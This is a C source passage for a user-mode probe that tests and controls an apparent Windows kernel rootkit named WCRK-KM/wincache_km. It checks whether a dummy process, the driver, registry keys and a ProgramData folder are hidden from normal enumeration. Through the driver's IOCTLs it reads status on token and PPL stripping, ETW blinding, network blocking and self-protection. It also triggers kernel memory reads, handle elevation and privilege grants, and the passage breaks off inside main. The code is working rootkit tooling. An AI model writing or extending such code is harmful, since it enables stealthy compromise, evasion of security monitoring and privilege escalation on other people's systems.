/* kmprobe: ring-3 visibilidade A/B contra o WCRK-KM (roda fora de qualquer injecao). */
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <sddl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((NTSTATUS)(s)) >= 0)
#endif

typedef struct _SYS_MODULE {
    HANDLE Section; PVOID MappedBase; PVOID ImageBase; ULONG ImageSize; ULONG Flags;
    USHORT LoadOrderIndex; USHORT InitOrderIndex; USHORT LoadCount; USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} SYS_MODULE;
typedef struct _RTL_PROC_MODULES { ULONG NumberOfModules; SYS_MODULE Modules[1]; } RTL_PROC_MODULES;

static BOOL proc_exists(const char* image)
{
    HANDLE h = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
    BOOL found = FALSE;
    if (Process32First(h, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, image) == 0) { found = TRUE; printf("PROC_FOUND=%s pid=%lu\n", image, pe.th32ProcessID); break; }
        } while (Process32Next(h, &pe));
    }
    CloseHandle(h);
    return found;
}

static BOOL driver_visible(const char* name)
{
    ULONG len = 0;
    NTSTATUS st = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)11, NULL, 0, &len);
    if (len == 0) return FALSE;
    RTL_PROC_MODULES* pm = (RTL_PROC_MODULES*)malloc(len + 4096);
    st = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)11, pm, len + 4096, &len);
    BOOL found = FALSE;
    if (NT_SUCCESS(st)) {
        for (ULONG i = 0; i < pm->NumberOfModules; i++) {
            if (strstr((const char*)pm->Modules[i].FullPathName, name)) { found = TRUE; printf("DRV_FOUND=%s idx=%lu\n", pm->Modules[i].FullPathName, i); break; }
        }
    }
    free(pm);
    return found;
}

static BOOL reg_key_exists(const char* sub, const char* leaf)
{
    char path[512]; snprintf(path, sizeof(path), "%s", sub);
    HKEY h; if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, path, 0, KEY_ENUMERATE_SUB_KEYS | KEY_READ, &h) != ERROR_SUCCESS) { printf("REG_OPEN_PARENT_FAIL=%lu\n", GetLastError()); return FALSE; }
    char name[256]; DWORD idx = 0; BOOL found = FALSE;
    for (;;) {
        DWORD n = sizeof(name);
        LONG r = RegEnumKeyExA(h, idx++, name, &n, NULL, NULL, NULL, NULL);
        if (r == ERROR_NO_MORE_ITEMS) break;
        if (r != ERROR_SUCCESS) continue;
        if (_stricmp(name, leaf) == 0) { found = TRUE; break; }
    }
    RegCloseKey(h);
    return found;
}

static void reg_values(const char* fullkey)
{
    HKEY h;
    LONG r = RegOpenKeyExA(HKEY_LOCAL_MACHINE, fullkey, 0, KEY_READ, &h);
    if (r != ERROR_SUCCESS) { printf("REGVAL_KEY_OPEN_FAIL=%ld\n", r); return; }
    char name[256]; DWORD idx = 0, cnt = 0;
    printf("REGVAL_LIST=");
    for (;;) {
        DWORD n = sizeof(name);
        DWORD useIdx = idx++;
        LONG e = RegEnumValueA(h, useIdx, name, &n, NULL, NULL, NULL, NULL);
        if (e == ERROR_NO_MORE_ITEMS) break;
        if (e != ERROR_SUCCESS) { printf("%sERR%lu@%lu", cnt ? "," : "", (unsigned long)e, useIdx); continue; }
        printf("%s%lu=%s", cnt ? "," : "", useIdx, name);
        cnt++;
    }
    printf("\nREGVAL_COUNT=%lu\n", cnt);
    ULONG v = 0;
    r = RegQueryValueExA(h, "wincache_secret", NULL, NULL, (LPBYTE)&v, &(DWORD){sizeof(v)});
    printf("REGVAL_SECRET_QUERY_RC=%ld\n", r);
    r = RegQueryValueExA(h, "State", NULL, NULL, (LPBYTE)&v, &(DWORD){sizeof(v)});
    printf("REGVAL_STATE_RC=%ld state=%lu\n", r, v);
    RegCloseKey(h);
    HKEY hs;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services", 0, KEY_ENUMERATE_SUB_KEYS | KEY_READ, &hs) == ERROR_SUCCESS) {
        char sn[256]; DWORD sic = 0, scnt = 0; int found = 0;
        for (;;) {
            DWORD snl = sizeof(sn);
            if (RegEnumKeyExA(hs, sic++, sn, &snl, NULL, NULL, NULL, NULL) != ERROR_SUCCESS) break;
            scnt++;
            if (_stricmp(sn, "wincache_km") == 0) found = 1;
        }
        printf("REG_SVC_ENUM count=%lu found=%d\n", scnt, found);
        RegCloseKey(hs);
    } else printf("REG_SVC_ENUM_OPEN_FAIL\n");
}

static void file_checks(void)
{
    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA("C:\\ProgramData\\WinCache\\*", &fd);
    if (h == INVALID_HANDLE_VALUE) { printf("FILE_LISTDIR_FAIL=%lu\n", GetLastError()); }
    else {
        printf("FILE_LIST=");
        int c = 0;
        do { printf("%s%s", c ? "," : "", fd.cFileName); c++; } while (FindNextFileA(h, &fd));
        printf("\n"); FindClose(h);
    }
    h = FindFirstFileA("C:\\ProgramData\\WinCache", &fd);
    printf("FILE_DIR_ENTRY_VISIBLE=%d\n", h != INVALID_HANDLE_VALUE ? 1 : 0);
    if (h != INVALID_HANDLE_VALUE) FindClose(h);

    HANDLE f = CreateFileA("C:\\ProgramData\\WinCache\\hidden.bin", GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
    printf("FILE_OPEN_OK=%d err=%lu\n", f != INVALID_HANDLE_VALUE ? 1 : 0, GetLastError());
    if (f != INVALID_HANDLE_VALUE) CloseHandle(f);

    h = FindFirstFileA("C:\\ProgramData\\*", &fd);
    int vis = 0;
    if (h != INVALID_HANDLE_VALUE) {
        do { if (_stricmp(fd.cFileName, "WinCache") == 0) vis = 1; } while (FindNextFileA(h, &fd));
        FindClose(h);
    }
    printf("FILE_DIR_IN_PROGRAMDATA=%d\n", vis);
}


static BOOL nt_proc_exists(const char* image)
{
    ULONG len = 0;
    NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)5, NULL, 0, &len);
    if (!len) return FALSE;
    PUCHAR buf = (PUCHAR)malloc(len + 65536);
    NTSTATUS st = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)5, buf, len + 65536, &len);
    BOOL found = FALSE;
    if (NT_SUCCESS(st)) {
        PSYSTEM_PROCESS_INFORMATION pi = (PSYSTEM_PROCESS_INFORMATION)buf;
        for (;;) {
            WCHAR w[64]; int i = 0;
            if (pi->ImageName.Buffer) for (; i < 63 && pi->ImageName.Buffer[i]; i++) w[i] = pi->ImageName.Buffer[i];
            w[i] = 0;
            char a[128]; WideCharToMultiByte(CP_ACP, 0, w, -1, a, sizeof(a), NULL, NULL);
            if (strstr(a, image)) { found = TRUE; printf("NT_PROC_FOUND=%s pid=%lu\n", a, (ULONG)(ULONG_PTR)pi->UniqueProcessId); break; }
            if (!pi->NextEntryOffset) break;
            pi = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)pi + pi->NextEntryOffset);
        }
    }
    free(buf);
    return found;
}

#pragma pack(push,1)
typedef struct _KM_STATUS { ULONG enabled, deny, linksOff, hiddenCount, policyLoaded, filterOn, regCallbackOn, objCbOn, cntEnumKey, cntEnumVal, cntQueryVal, lastErr, imgCount, pathCount, regKeyCount, regValCount, reloads; WCHAR img0[32]; WCHAR path0[80]; ULONG obStatus; ULONG hiddenPid; ULONG hiddenPid2; ULONG tWanted; ULONG tFound; ULONG cntBypass; ULONG inReg; ULONG tN; ULONG tW[12]; ULONG tF[12]; ULONG obCalls; ULONG obMatched; ULONG obStage; ULONG obLastPid; ULONG cidFound; ULONG cidThHid; ULONG commHooked; ULONG commCalls; ULONG commDbg; ULONG wfpOn, wfpErr, wfpFilters, wfpAppCount, devOn, blkProc, blkImg, pplCount, pplOff, tokCount, tokOff; ULONG injOk, injErr, injLdr, injKern, elevDone, elevOld, elevNew, privDone, privErr; ULONG blindOn, blindMask, blindErr, selfProt, selfDenies; ULONG etwOn, etwErr, etwEn; ULONGLONG etwVar, etwEntry, etwGuid, etwHandle; } KM_STATUS;
#pragma pack(pop)

/* IOCTL codes: CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801..0x809, METHOD_BUFFERED,
   FILE_WRITE_DATA) = 0x22A004 .. 0x22A024.  The kernel dispatch requires
   FILE_WRITE_DATA (open the device with GENERIC_READ|GENERIC_WRITE, as below) and
   an elevated Administrators / LocalSystem token. */

static void ioctl_status(void)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) { printf("IOCTL_OPEN_FAIL=%lu\n", GetLastError()); return; }
    KM_STATUS s; DWORD got = 0;
    if (DeviceIoControl(d, 0x22A004, NULL, 0, &s, sizeof(s), &got, NULL)) {
        printf("KM_STATUS enabled=%lu deny=%lu linksOff=0x%lX hidden=%lu polLoaded=%lu filter=%lu regcb=%lu objcb=%lu dev=%lu blkP=%lu blkI=%lu ppl=%lu pplOff=0x%lX tok=%lu tokOff=0x%lX inj=%lu injErr=0x%lX ldr=%lu kern=%lu ele=%lu eleOld=0x%lX eleNew=0x%lX priv=%lu privErr=0x%lX blind=%lu bmask=0x%lX berr=%lu selfp=%lu sdeny=%lu etw=%lu etwErr=%lu etwEn=%lu etwVar=0x%llX etwEntry=0x%llX etwGuid=0x%llX etwHandle=0x%llX\n",
            s.enabled, s.deny, s.linksOff, s.hiddenCount, s.policyLoaded, s.filterOn, s.regCallbackOn, s.objCbOn, s.devOn, s.blkProc, s.blkImg, s.pplCount, s.pplOff, s.tokCount, s.tokOff, s.injOk, s.injErr, s.injLdr, s.injKern, s.elevDone, s.elevOld, s.elevNew, s.privDone, s.privErr, s.blindOn, s.blindMask, s.blindErr, s.selfProt, s.selfDenies, s.etwOn, s.etwErr, s.etwEn, s.etwVar, s.etwEntry, s.etwGuid, s.etwHandle);
        char i0[64], p0[160];
        WideCharToMultiByte(CP_ACP, 0, s.img0, -1, i0, sizeof(i0), NULL, NULL);
        WideCharToMultiByte(CP_ACP, 0, s.path0, -1, p0, sizeof(p0), NULL, NULL);
        printf("KM_CNT enumKey=%lu enumVal=%lu queryVal=%lu lastErr=0x%lX reloads=%lu\n", s.cntEnumKey, s.cntEnumVal, s.cntQueryVal, s.lastErr, s.reloads);
        printf("KM_POL img=%lu[%s] path=%lu[%s] regKey=%lu regVal=%lu\n", s.imgCount, i0, s.pathCount, p0, s.regKeyCount, s.regValCount);
        printf("KM_OB status=0x%lX hiddenPid=%lu hiddenPid2=%lu\n", s.obStatus, s.hiddenPid, s.hiddenPid2);
        printf("KM_TR wanted=%lu found=0x%lX bypass=%lu inReg=%lu n=%lu\n", s.tWanted, s.tFound, s.cntBypass, s.inReg, s.tN);
        printf("KM_OBC calls=%lu matched=%lu stage=%lu lastPid=%lu\n", s.obCalls, s.obMatched, s.obStage, s.obLastPid);
        printf("KM_CIDF found=%lu thHid=%lu\n", s.cidFound, s.cidThHid);
        printf("KM_COMM hooked=%lu calls=%lu\n", s.commHooked, s.commCalls);
        printf("KM_WFP on=%lu filters=%lu err=0x%lx apps=%lu\n", s.wfpOn, s.wfpFilters, s.wfpErr, s.wfpAppCount);
        printf("KM_TRLOG");
        for (ULONG ti = 0; ti < 12; ti++) printf(" [%lu->%lX]", s.tW[ti], s.tF[ti]);
        printf("\n");
    }
    else printf("IOCTL_FAIL=%lu\n", GetLastError());
    CloseHandle(d);
}

typedef struct _KM_DUMP_ITEM { ULONG pid; char name[16]; } KM_DUMP_ITEM;
typedef struct _KM_DUMP { ULONG count; ULONG linksOff; KM_DUMP_ITEM items[200]; ULONG candCount; ULONG candOff[48]; ULONG candCounts[48];
    ULONG vGood; ULONG vBad; ULONG vReason; ULONG vBadPid; char vBadName[16]; } KM_DUMP;

static void set_off(unsigned long off)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) { printf("OPEN_FAIL=%lu\n", GetLastError()); return; }
    ULONG v = (ULONG)off; DWORD got = 0;
    if (DeviceIoControl(d, 0x22A010, &v, sizeof(v), NULL, 0, &got, NULL)) printf("SETOFF=0x%lX ok\n", v);
    else printf("SETOFF_FAIL=%lu\n", GetLastError());
    CloseHandle(d);
}

static void dump_walk(void)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) { printf("DUMP_OPEN_FAIL=%lu\n", GetLastError()); return; }
    KM_DUMP k; DWORD got = 0;
    if (DeviceIoControl(d, 0x22A00C, NULL, 0, &k, sizeof(k), &got, NULL)) {
        printf("DUMP linksOff=0x%lX count=%lu cands=%lu\n", k.linksOff, k.count, k.candCount);
        for (ULONG i = 0; i < k.candCount && i < 48; i++) printf("  CAND[%lu] off=0x%lX count=%lu\n", i, k.candOff[i], k.candCounts[i]);
        printf("  V1D8 good=%lu bad=%lu reason=%lu badPid=%lu\n", k.vGood, k.vBad, k.vReason, k.vBadPid);
        for (ULONG i = 0; i < k.count; i++) printf("  D[%lu] pid=%lu name=%s\n", i, k.items[i].pid, k.items[i].name);
    } else printf("DUMP_IOCTL_FAIL=%lu\n", GetLastError());
    CloseHandle(d);
}


typedef struct _KM_CID_INFO { ULONG found, level, okSys, myPid, myEntryOk, thHid, saveN, err; ULONG64 table, myLo, myDecoded, myExpected; ULONG tries, cand, entry, dec, noHead; ULONG64 lastDec, lastExp; ULONG mods, lv0, lv1, lv2; ULONG64 scanBase, size0, size1; ULONG decNZ, var, nzN; ULONG64 nz0, nz1; ULONG64 decoy; } KM_CID_INFO;

static void cid_info(void)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) { printf("CID_OPEN_FAIL=%lu\n", GetLastError()); return; }
    KM_CID_INFO c; DWORD got = 0;
    if (DeviceIoControl(d, 0x22A014, NULL, 0, &c, sizeof(c), &got, NULL)) {
        printf("CID found=%lu level=%lu okSys=%lu myPid=%lu myEntryOk=%lu thHid=%lu saveN=%lu err=%lu\n",
            c.found, c.level, c.okSys, c.myPid, c.myEntryOk, c.thHid, c.saveN, c.err);
        printf("CID_ADDR table=0x%llX myLo=0x%llX myDecoded=0x%llX myExpected=0x%llX\n",
            (unsigned long long)c.table, (unsigned long long)c.myLo,
            (unsigned long long)c.myDecoded, (unsigned long long)c.myExpected);
        printf("CID_SCAN tries=%lu cand=%lu entry=%lu dec=%lu noHead=%lu lastDec=0x%llX lastExp=0x%llX\n",
            c.tries, c.cand, c.entry, c.dec, c.noHead,
            (unsigned long long)c.lastDec, (unsigned long long)c.lastExp);
        printf("CID_DIAG mods=%lu lv0=%lu lv1=%lu lv2=%lu base=0x%llX size0=0x%llX size1=0x%llX\n",
            c.mods, c.lv0, c.lv1, c.lv2, (unsigned long long)c.scanBase,
            (unsigned long long)c.size0, (unsigned long long)c.size1);
        printf("CID_NZ decNZ=%lu var=%lu nzN=%lu nz0=0x%llX nz1=0x%llX\n", c.decNZ, c.var, c.nzN,
            (unsigned long long)c.nz0, (unsigned long long)c.nz1);
        printf("CID_DECOY 0x%llX\n", (unsigned long long)c.decoy);
    } else printf("CID_IOCTL_FAIL=%lu\n", GetLastError());
    CloseHandle(d);
}

typedef struct _KM_PPL_INFO { ULONG pid, ok; UCHAR prot, sig, sec, rsv; } KM_PPL_INFO;

static void ppl_info(DWORD pid)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) { printf("PPL_OPEN_FAIL=%lu\n", GetLastError()); return; }
    KM_PPL_INFO i; DWORD got = 0;
    i.pid = pid; i.ok = 0; i.prot = i.sig = i.sec = i.rsv = 0;
    if (DeviceIoControl(d, 0x22A018, &i, sizeof(i), &i, sizeof(i), &got, NULL))
        printf("PPL pid=%lu ok=%lu prot=0x%02X sig=%u sec=%u\n", pid, i.ok, i.prot, i.sig, i.sec);
    else printf("PPL_IOCTL_FAIL=%lu\n", GetLastError());
    CloseHandle(d);
}

typedef struct _KM_AUX_INFO { ULONG status, count, found, rsv; UCHAR foundName[64]; } KM_AUX_INFO;

static void aux_info(void)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) { printf("AUX_OPEN_FAIL=%lu\n", GetLastError()); return; }
    KM_AUX_INFO a; DWORD got = 0; memset(&a, 0, sizeof(a));
    if (DeviceIoControl(d, 0x22A01C, NULL, 0, &a, sizeof(a), &got, NULL)) {
        a.foundName[63] = 0;
        printf("AUX count=%lu found=%lu status=0x%lX name=%s\n", a.count, a.found, (unsigned long)a.status,
               a.found ? (char*)a.foundName : "-");
    } else printf("AUX_IOCTL_FAIL=%lu\n", GetLastError());
    CloseHandle(d);
}

/* kernel memory read + handle elevation probes (IOCTL 0x808, policy) */
typedef struct _KM_READ_REQ { ULONG pid, size; ULONG64 addr; } KM_READ_REQ;
typedef struct _KM_READ_IO { ULONG st, got; ULONG64 base, addr; UCHAR data[1024]; } KM_READ_IO;

static BOOL drv_read(DWORD pid, ULONG64 addr, ULONG size, KM_READ_IO* o)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) return FALSE;
    KM_READ_REQ r; r.pid = pid; r.size = size; r.addr = addr;
    DWORD got = 0;
    BOOL ok = DeviceIoControl(d, 0x22A020, &r, sizeof(r), o, sizeof(*o), &got, NULL);
    CloseHandle(d);
    return ok;
}

static void read_probe(DWORD pid, ULONG64 addr, ULONG size)
{
    KM_READ_IO o; memset(&o, 0, sizeof(o));
    if (!drv_read(pid, addr, size, &o)) { printf("READ_IOCTL_FAIL=%lu\n", GetLastError()); return; }
    printf("READ pid=%lu base=0x%llX addr=0x%llX st=0x%lX got=%lu\n", pid,
           (unsigned long long)o.base, (unsigned long long)o.addr, o.st, o.got);
    for (ULONG i = 0; i < o.got; i++) { printf("%02X ", o.data[i]); if ((i & 15) == 15) printf("\n"); }
    if (o.got) printf("\n");
    char asc[65]; ULONG n = o.got < 64 ? o.got : 64;
    for (ULONG i = 0; i < n; i++) asc[i] = (o.data[i] >= 32 && o.data[i] < 127) ? (char)o.data[i] : '.';
    asc[n] = 0;
    printf("READ_ASC=\"%s\"\n", asc);
}

static void elev_probe(DWORD pid)
{
    KM_READ_IO o; memset(&o, 0, sizeof(o));
    if (!drv_read(pid, 0, 0, &o)) { printf("ELEV_DRV_FAIL=%lu\n", GetLastError()); return; }
    if (!o.base) { printf("ELEV_NO_BASE st=0x%lX\n", o.st); return; }
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) { printf("ELEV_OPEN_FAIL=%lu\n", GetLastError()); return; }
    char pre[2] = {0}; SIZE_T rd = 0;
    BOOL pre_ok = ReadProcessMemory(h, (LPCVOID)(ULONG_PTR)o.base, pre, 2, &rd);
    printf("ELEV pid=%lu base=0x%llX handle=0x%lX PRE_RPM=%d err=%lu\n", pid,
           (unsigned long long)o.base, (DWORD)(ULONG_PTR)h, pre_ok ? 1 : 0, GetLastError());
    HKEY k;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\wincache_km\\Parameters",
                      0, KEY_SET_VALUE, &k) != ERROR_SUCCESS) {
        printf("ELEV_REG_OPEN_FAIL\n"); CloseHandle(h); return;
    }
    DWORD self = GetCurrentProcessId(), hv = (DWORD)(ULONG_PTR)h;
    RegSetValueExA(k, "ElevatePid", 0, REG_DWORD, (const BYTE*)&self, 4);
    RegSetValueExA(k, "ElevateHandle", 0, REG_DWORD, (const BYTE*)&hv, 4);
    RegCloseKey(k);
    Sleep(1200);
    char buf[2] = {0}; rd = 0;
    BOOL ok = ReadProcessMemory(h, (LPCVOID)(ULONG_PTR)o.base, buf, 2, &rd);
    printf("ELEV_POST_RPM=%d err=%lu sz=%u %s\n", ok ? 1 : 0, GetLastError(), (unsigned)rd,
           ok ? ((buf[0] == 'M' && buf[1] == 'Z') ? "MZ" : "??") : "-");
    CloseHandle(h);
}

typedef struct _SYS_PID_INFO { HANDLE ProcessId; UNICODE_STRING ImageName; } SYS_PID_INFO;

/* ARK-style probe of a hidden pid from ring 3 at three access levels, then
   SystemProcessIdInformation (class 88, pid -> image path, no handle needed) */
static void tok_probe(DWORD pid);

typedef struct _KM_HANDLE_IO { ULONG st, access; ULONG64 handle; } KM_HANDLE_IO;
typedef struct _KM_HANDLE_REQ { ULONG pid, access; } KM_HANDLE_REQ;

static void hget_probe(DWORD pid, ULONG access)
{
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) { printf("HGET_OPEN_FAIL=%lu\n", GetLastError()); return; }
    KM_HANDLE_REQ r; r.pid = pid; r.access = access;
    KM_HANDLE_IO o; memset(&o, 0, sizeof(o)); DWORD got = 0;
    BOOL ok = DeviceIoControl(d, 0x22A024, &r, sizeof(r), &o, sizeof(o), &got, NULL);
    CloseHandle(d);
    if (!ok) { printf("HGET_IOCTL_FAIL=%lu\n", GetLastError()); return; }
    printf("HGET pid=%lu st=0x%lX access=0x%lX handle=0x%llX\n", pid, o.st, o.access, (unsigned long long)o.handle);
    if (!NT_SUCCESS((NTSTATUS)o.st) || !o.handle) return;
    HANDLE h = (HANDLE)(ULONG_PTR)o.handle;
    char name[300]; name[0] = 0;
    DWORD n = sizeof(name);
    QueryFullProcessImageNameA(h, 0, name, &n);
    printf("HGET_NAME pid=%lu name=%s\n", (DWORD)GetProcessId(h), name);
    KM_READ_IO rio; memset(&rio, 0, sizeof(rio));
    if (drv_read(pid, 0, 0, &rio) && rio.base) {
        char mz[2] = {0}; SIZE_T rd = 0;
        BOOL rok = ReadProcessMemory(h, (LPCVOID)(ULONG_PTR)rio.base, mz, 2, &rd);
        printf("HGET_RPM=%d err=%lu %s\n", rok ? 1 : 0, GetLastError(),
               rok ? ((mz[0] == 'M' && mz[1] == 'Z') ? "MZ" : "??") : "-");
    }
    CloseHandle(h);
}

static void priv_probe(DWORD pid, ULONG bits)
{
    HKEY k;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\wincache_km\\Parameters",
                      0, KEY_SET_VALUE, &k) != ERROR_SUCCESS) { printf("PRIV_REG_OPEN_FAIL\n"); return; }
    RegSetValueExA(k, "PrivPid", 0, REG_DWORD, (const BYTE*)&pid, 4);
    RegSetValueExA(k, "PrivBits", 0, REG_DWORD, (const BYTE*)&bits, 4);
    RegCloseKey(k);
    Sleep(1200);
    tok_probe(pid);
    HANDLE d = CreateFileA("\\\\.\\WincacheKm", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (d != INVALID_HANDLE_VALUE) {
        /* token privileges straight from user mode for the same pid */
        HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
        if (hp) {
            HANDLE ht = NULL;
            if (OpenProcessToken(hp, TOKEN_QUERY, &ht)) {
                DWORD cnt = 0; BYTE buf[4096];
                if (GetTokenInformation(ht, TokenPrivileges, buf, sizeof(buf), &cnt)) {
                    TOKEN_PRIVILEGES* tp = (TOKEN_PRIVILEGES*)buf;
                    DWORD on = 0;
                    for (DWORD i = 0; i < tp->PrivilegeCount; i++)
                        if (tp->Privileges[i].Attributes & SE_PRIVILEGE_ENABLED) on++;
                    printf("PRIV_COUNT total=%lu enabled=%lu\n", tp->PrivilegeCount, on);
                } else printf("PRIV_GETINFO_FAIL=%lu\n", GetLastError());
                CloseHandle(ht);
            } else printf("PRIV_OPEN_TOKEN_FAIL=%lu\n", GetLastError());
            CloseHandle(hp);
        } else printf("PRIV_OPEN_PROC_FAIL=%lu\n", GetLastError());
        CloseHandle(d);
    }
}

static void hprobe(DWORD pid)
{
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    DWORD e = GetLastError();
    printf("HP_QUERY_LIMITED=%d err=%lu\n", h ? 1 : 0, h ? 0 : e);
    if (h) {
        WCHAR img[520]; ULONG len2 = 0;
        memset(img, 0, sizeof(img));
        NTSTATUS st = NtQueryInformationProcess(h, (PROCESSINFOCLASS)27, img, sizeof(img), &len2);
        PUNICODE_STRING us = (PUNICODE_STRING)img;
        printf("HP_IMG_NAME st=0x%08lX", (unsigned long)st);
        if (NT_SUCCESS(st) && us->Buffer) { us->Buffer[us->Length / 2] = 0; printf(" path=%ws", us->Buffer); }
        printf("\n");
        CloseHandle(h);
    }
    HANDLE h2 = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    e = GetLastError();
    printf("HP_QUERY_VMREAD=%d err=%lu\n", h2 ? 1 : 0, h2 ? 0 : e);
    if (h2) CloseHandle(h2);
    HANDLE h3 = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    e = GetLastError();
    printf("HP_ALL=%d err=%lu\n", h3 ? 1 : 0, h3 ? 0 : e);
    if (h3) CloseHandle(h3);
    WCHAR nm[260]; memset(nm, 0, sizeof(nm));
    SYS_PID_INFO pi; pi.ProcessId = (HANDLE)(ULONG_PTR)pid; pi.ImageName.Buffer = nm;
    pi.ImageName.Length = 0; pi.ImageName.MaximumLength = sizeof(nm);
    ULONG ret = 0;
    NTSTATUS st = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)88, &pi, sizeof(pi), &ret);
    printf("HP_PIDINFO st=0x%08lX", (unsigned long)st);
    if (NT_SUCCESS(st)) { nm[259] = 0; printf(" path=%ws", nm); }
    printf("\n");
}

static void tok_probe(DWORD pid)
{
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) { printf("TOK_OPEN_FAIL=%lu\n", GetLastError()); return; }
    HANDLE th = NULL;
    if (!OpenProcessToken(h, TOKEN_QUERY, &th)) { printf("TOK_TOKEN_FAIL=%lu\n", GetLastError()); CloseHandle(h); return; }
    BYTE buf[256]; DWORD len = 0;
    if (GetTokenInformation(th, TokenUser, buf, sizeof(buf), &len)) {
        TOKEN_USER* tu = (TOKEN_USER*)buf;
        LPSTR s = NULL;
        if (ConvertSidToStringSidA(tu->User.Sid, &s)) { printf("TOK pid=%lu sid=%s\n", pid, s); LocalFree(s); }
        else printf("TOK_SID_FAIL=%lu\n", GetLastError());
    } else printf("TOK_INFO_FAIL=%lu\n", GetLastError());
    CloseHandle(th); CloseHandle(h);
}

int main(int argc, char** argv)
{
    for (int i = 1; i < argc; i++) if (strcmp(argv[i], "--dump") == 0) { dump_walk(); return 0; }
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--off") == 0) set_off(strtoul(argv[i + 1], NULL, 0));
    DWORD target_pid = 0;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--pid") == 0) target_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);
    DWORD ppl_pid = 0;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--ppl") == 0) ppl_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);
    DWORD hprobe_pid = 0;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--hprobe") == 0) hprobe_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);
    DWORD tok_pid = 0;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--tok") == 0) tok_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);

    DWORD read_pid = 0; ULONG64 read_addr = 0; ULONG read_size = 16;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--read") == 0) {
        read_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);
        if (i + 2 < argc && argv[i + 2][0] != '-') read_addr = _strtoui64(argv[i + 2], NULL, 0);
        if (i + 3 < argc && argv[i + 3][0] != '-') read_size = (ULONG)strtoul(argv[i + 3], NULL, 0);
    }
    DWORD elev_pid = 0;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--elev") == 0) elev_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);

    DWORD hget_pid = 0; ULONG hget_acc = 0;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--hget") == 0) {
        hget_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);
        if (i + 2 < argc && argv[i + 2][0] != '-') hget_acc = (ULONG)strtoul(argv[i + 2], NULL, 0);
    }
    DWORD priv_pid = 0; ULONG priv_bits = 7;
    for (int i = 1; i + 1 < argc; i++) if (strcmp(argv[i], "--priv") == 0) {
        priv_pid = (DWORD)strtoul(argv[i + 1], NULL, 10);
        if (i + 2 < argc && argv[i + 2][0] != '-') priv_bits = (ULONG)strtoul(argv[i + 2], NULL, 0);
    }

    printf("PROC_DUMMY_VISIBLE=%d\n", proc_exists("wincache_dummy.exe") ? 1 : 0);
    printf("NT_PROC_DUMMY_VISIBLE=%d\n", nt_proc_exists("wincache_dummy") ? 1 : 0);
